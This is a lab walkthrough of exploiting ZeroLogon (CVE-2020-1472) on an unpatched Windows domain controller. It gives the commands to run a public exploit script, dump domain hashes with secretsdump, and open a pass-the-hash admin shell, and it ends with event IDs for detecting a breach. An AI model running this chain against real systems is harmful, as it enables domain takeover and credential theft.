# Analyze and Exploit ZeroLogon: CVE-2020-1472
For this project, I will be analyzing and exploiting CVE-2020-1472, an extremely powerful Windows domain controller exploit that can grant privilege escalation all the way to domain admin access. ZeroLogon was initially discovered by the research at [Secura](https://www.secura.com/blog/zero-logon) and registered at the highest security risk. The vulnerability takes advantage of some weak cryptography in the Netlogon Remote protocol where forcing 16 bytes of 0's will allow the attacker to change the Domain Admins password. This can be done without authorization due to Netlogon sessions being unencrypted and provides a 1 in 256 chance of working. 
The vulnerability has since been patched by Windows and is now detected by Windows Defender.

## Configuring the PoC Environment
This attack is simple to leverage if you have a foothold in the same network as the domain controller. For my example, this will be a Kali Linux host on the same network as a Windows Server 2019. It's crucial that this Windows Server is not updated to test this exploit as Microsoft patched it fairly quickly after being released. 
### On Kali
* Update Kail: ` sudo apt update `
  * I needed to get a new signature in order to update my packages: ` wget -q -O - archive.kali.org/archive-key.asc | apt-key add `
* Install python3: ` sudo apt install python3 `
* Install distutils: ` sudo apt install python3-distutils `
* Install pip: ` sudo apt install python3-pip `
* Install virtual environment for python: ` python3 -m pip install virtualenv `
* Create a virtual environment to put the attack script in: ` python3 -m virtualenv ZeroLogonEnv `
* Enter the virtual environment: ` source ZeroLogonEnv/bin/activate `
* Install the most recent version of the [impacket](https://github.com/SecureAuthCorp/impacket) module, at least 0.9.22: ` pip install git+https://github.com/SecureAuthCorp/Impacket `
* Install evil-winrm, a powerful offensive shell that we will use to connect to the domain controller: ` gem install evil-winrm `

## Launching the Exploit
With the domain controller running we will launch everything from the kali box.
* Start by scanning the network with nmap to find the domain controller, I saved mine to a file and utilized the address: ` nmap -sV -sC -oA scan/initial 192.168.194.128
 `
* Clone this script designed by Sq00ky from TryHackMe, this contains the actual exploit: `git clone https://github.com/Sq00ky/Zero-Logon-Exploit.git `
💡 This is the point of no return, the script will create a null password which will expose the domain controller. The domain controller may not function properly. Save a snapshot of the DC.
* Run the script using the hostname of the domain controller and it's IP address: ` python3 zeroLogon-NullPass.py AD01 192.168.194.128 ` 
* Run this script from Impacket to view all of the accounts and hashes: ` secretsdump.py -just-dc -no-pass AD01\$@192.168.194.128 `
* Launch a shell to the administrators account without a password using their hash: ` evil-wimrm -u Administrator -H cc1e04fc11a158d2196a7e9efa7a7069 -i 192.168.194.128 `

## Noticing Your System was Breached
This is an extremely powerful exploit, if your domain controllers fell victim to ZeroLogon a malicious user could already have domain admin access. Fortunately, there is a way to view ZeroLogon in Windows Event Viewer.  
The most common clues are these two events:
* Windows Event ID 4742 "A computer account was changed"
* Windows Event ID 4672 "Special privileges assigned to new logon"
The exploit also has the ability to corrupt the domain controller if the password is not replaced post exploit

## Further Research & Sources
* NIST- [CVE-2020-1472](https://nvd.nist.gov/vuln/detail/CVE-2020-1472)

* Secura- [White Pages](https://www.secura.com/blog/zero-logon)

* StormWind Studios- [Protect Your Organization from the ZeroLogon Attack](https://youtu.be/RXZS1yKD8FQ)

* DarkSec- [TryHackMe Zero Logon Official Walkthrough](https://youtu.be/yN-QeaoRWv0)
